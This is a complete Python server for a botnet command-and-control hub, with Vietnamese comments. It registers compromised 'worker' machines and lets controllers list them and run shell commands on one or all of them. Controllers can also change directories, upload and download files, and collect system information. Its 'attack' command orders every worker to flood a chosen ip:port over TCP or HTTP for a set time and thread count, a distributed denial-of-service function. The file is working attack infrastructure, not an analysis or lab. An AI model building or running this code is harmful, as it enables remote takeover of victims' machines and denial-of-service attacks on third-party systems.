#!/usr/bin/env python3
import socket
import threading
import time
import json
import struct
import traceback
import os
from typing import Dict, Tuple

HOST = "0.0.0.0"
PORT = int(os.getenv("HUB_PORT", "4444"))

# Token phải giống nhau giữa hub, worker, controller
AUTH_TOKEN = os.getenv("HUB_TOKEN", "CHANGE_ME")

TYPE_WORKER = "worker"
TYPE_CONTROLLER = "controller"

workers: Dict[int, Dict] = {}
controllers = set()
cid_counter = 0
lock = threading.Lock()


def send_msg(sock: socket.socket, obj: dict):
    data = json.dumps(obj).encode("utf-8")
    sock.sendall(struct.pack("!I", len(data)) + data)


def recv_exact(sock: socket.socket, n: int) -> bytes:
    buf = b""
    while len(buf) < n:
        chunk = sock.recv(n - len(buf))
        if not chunk:
            raise ConnectionError("peer disconnected")
        buf += chunk
    return buf


def recv_msg(sock: socket.socket) -> dict:
    header = recv_exact(sock, 4)
    (length,) = struct.unpack("!I", header)
    payload = recv_exact(sock, length)
    return json.loads(payload.decode("utf-8"))


def safe_close(sock: socket.socket):
    try: sock.shutdown(socket.SHUT_RDWR)
    except: pass
    try: sock.close()
    except: pass


def now() -> float:
    return time.time()


def broadcast_to_controllers(obj: dict):
    dead = []
    with lock:
        for c in controllers:
            try:
                send_msg(c, obj)
            except:
                dead.append(c)
        for d in dead:
            controllers.discard(d)


def handle_worker(cid: int, conn: socket.socket, addr: Tuple[str, int], meta: dict):
    global workers
    try:
        with lock:
            workers[cid] = {
                "conn": conn,
                "addr": addr,
                "name": meta.get("name", f"worker-{cid}"),
                "platform": meta.get("platform", "?"),
                "cwd": meta.get("cwd", ""),
                "last_seen": now(),
            }
        broadcast_to_controllers({"type": "event", "event": "worker_join", "cid": cid, "addr": addr[0]})

        while True:
            msg = recv_msg(conn)
            mtype = msg.get("type")
            if mtype == "heartbeat":
                with lock:
                    if cid in workers:
                        workers[cid]["last_seen"] = now()
            elif mtype == "sysinfo":
                broadcast_to_controllers({"type": "sysinfo", "cid": cid, "data": msg.get("data")})
            elif mtype == "exec_result":
                broadcast_to_controllers({
                    "type": "exec_result",
                    "cid": cid,
                    "ok": msg.get("ok", True),
                    "rc": msg.get("rc", 0),
                    "stdout": msg.get("stdout", ""),
                    "stderr": msg.get("stderr", "")
                })
            elif mtype in ("file_chunk", "file_done"):
                broadcast_to_controllers(msg)
            else:
                broadcast_to_controllers({"type": "raw_from_worker", "cid": cid, "msg": msg})
    except Exception:
        traceback.print_exc()
    finally:
        with lock:
            if cid in workers:
                del workers[cid]
        safe_close(conn)
        broadcast_to_controllers({"type": "event", "event": "worker_leave", "cid": cid, "addr": addr[0]})


def handle_controller(conn: socket.socket, addr: Tuple[str, int]):
    selected_cid = None
    try:
        controllers.add(conn)
        send_msg(conn, {"type": "hello", "msg": "controller_connected",
                        "commands": ["list", "select <id>", "exec <cmd>", "cd <path>",
                                     "broadcast <cmd>", "sysinfo", "upload <local> <remote>",
                                     "download <remote> <local>", "exit <id>", 
                                     "attack <ip:port> <useproxy(y/n)> <ATTACK MODE (tcp/http)> <time> <THREAD>", "quit"]})
        while True:
            req = recv_msg(conn)
            if req.get("type") != "controller_cmd":
                continue
            action = req.get("action", "")
            if action == "list":
                # luôn gửi toàn bộ danh sách worker hiện tại
                with lock:
                    data = []
                    for cid, info in workers.items():
                        data.append({
                            "cid": cid,
                            "ip": info["addr"][0],
                            "name": info["name"],
                            "platform": info["platform"],
                            "cwd": info["cwd"],
                            "last_seen": info["last_seen"],
                        })
                send_msg(conn, {"type": "list", "workers": data})

            elif action == "select":
                selected_cid = int(req.get("cid"))
                send_msg(conn, {"type": "selected", "cid": selected_cid})

            elif action == "sysinfo":
                with lock:
                    targets = list(workers.keys()) if req.get("broadcast") else [selected_cid]
                for cid in targets:
                    if cid is None: continue
                    w = workers.get(cid)
                    if not w: continue
                    send_msg(w["conn"], {"type": "sysinfo"})

            elif action == "exec":
                cmd = req.get("cmd", "")
                if not cmd: continue
                targets = list(workers.keys()) if req.get("broadcast") else [selected_cid]
                for cid in targets:
                    if cid is None: continue
                    w = workers.get(cid)
                    if not w: continue
                    send_msg(w["conn"], {"type": "exec", "cmd": cmd})

            elif action == "cd":
                path = req.get("path", "")
                w = workers.get(selected_cid or -1)
                if not w:
                    send_msg(conn, {"type": "error", "msg": "no worker selected"})
                    continue
                send_msg(w["conn"], {"type": "cd", "path": path})

            elif action in ("upload", "forward_chunk", "forward_done", "download"):
                w = workers.get(selected_cid or -1)
                if not w:
                    send_msg(conn, {"type": "error", "msg": "no worker selected"})
                    continue
                send_msg(w["conn"], req if action != "upload" else
                         {"type": "file_begin", "direction": "upload",
                          "session_id": req.get("session_id"), "remote_path": req.get("remote_path")})

            elif action == "exit_worker":
                cid = int(req.get("cid"))
                w = workers.get(cid)
                if w:
                    try:
                        send_msg(w["conn"], {"type": "exit"})
                    except:
                        pass

            elif action == "attack":
                with lock:
                    for cid, w in workers.items():
                        try:
                            send_msg(w["conn"], {
                                "type": "attack",
                                "target": req.get("target"),
                                "use_proxy": req.get("use_proxy"),
                                "mode": req.get("mode"),
                                "duration": req.get("duration"),
                                "threads": req.get("threads")
                            })
                        except:
                            pass

            elif action == "quit":
                with lock:
                    for cid, w in list(workers.items()):
                        try:
                            send_msg(w["conn"], {"type": "exit"})
                        except:
                            pass
                send_msg(conn, {"type": "bye"})
                break
    except Exception:
        pass
    finally:
        controllers.discard(conn)
        safe_close(conn)


def handle_client(conn: socket.socket, addr: Tuple[str, int]):
    try:
        hello = recv_msg(conn)
        if hello.get("type") != "hello" or hello.get("token") != AUTH_TOKEN:
            send_msg(conn, {"type": "error", "msg": "auth_failed"})
            safe_close(conn)
            return
        role = hello.get("role")
        if role == TYPE_WORKER:
            meta = hello.get("meta", {})
            global cid_counter
            with lock:
                cid_counter += 1
                cid = cid_counter
            send_msg(conn, {"type": "hello_ack", "cid": cid})
            handle_worker(cid, conn, addr, meta)
        elif role == TYPE_CONTROLLER:
            send_msg(conn, {"type": "hello_ack", "role": "controller"})
            handle_controller(conn, addr)
        else:
            send_msg(conn, {"type": "error", "msg": "unknown_role"})
    except Exception:
        safe_close(conn)


def accept_loop():
    server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    server.bind((HOST, PORT))
    server.listen(128)
    print(f"[HUB] Listening on {HOST}:{PORT}")
    try:
        while True:
            conn, addr = server.accept()
            threading.Thread(target=handle_client, args=(conn, addr), daemon=True).start()
    finally:
        server.close()


if __name__ == "__main__":
    accept_loop()
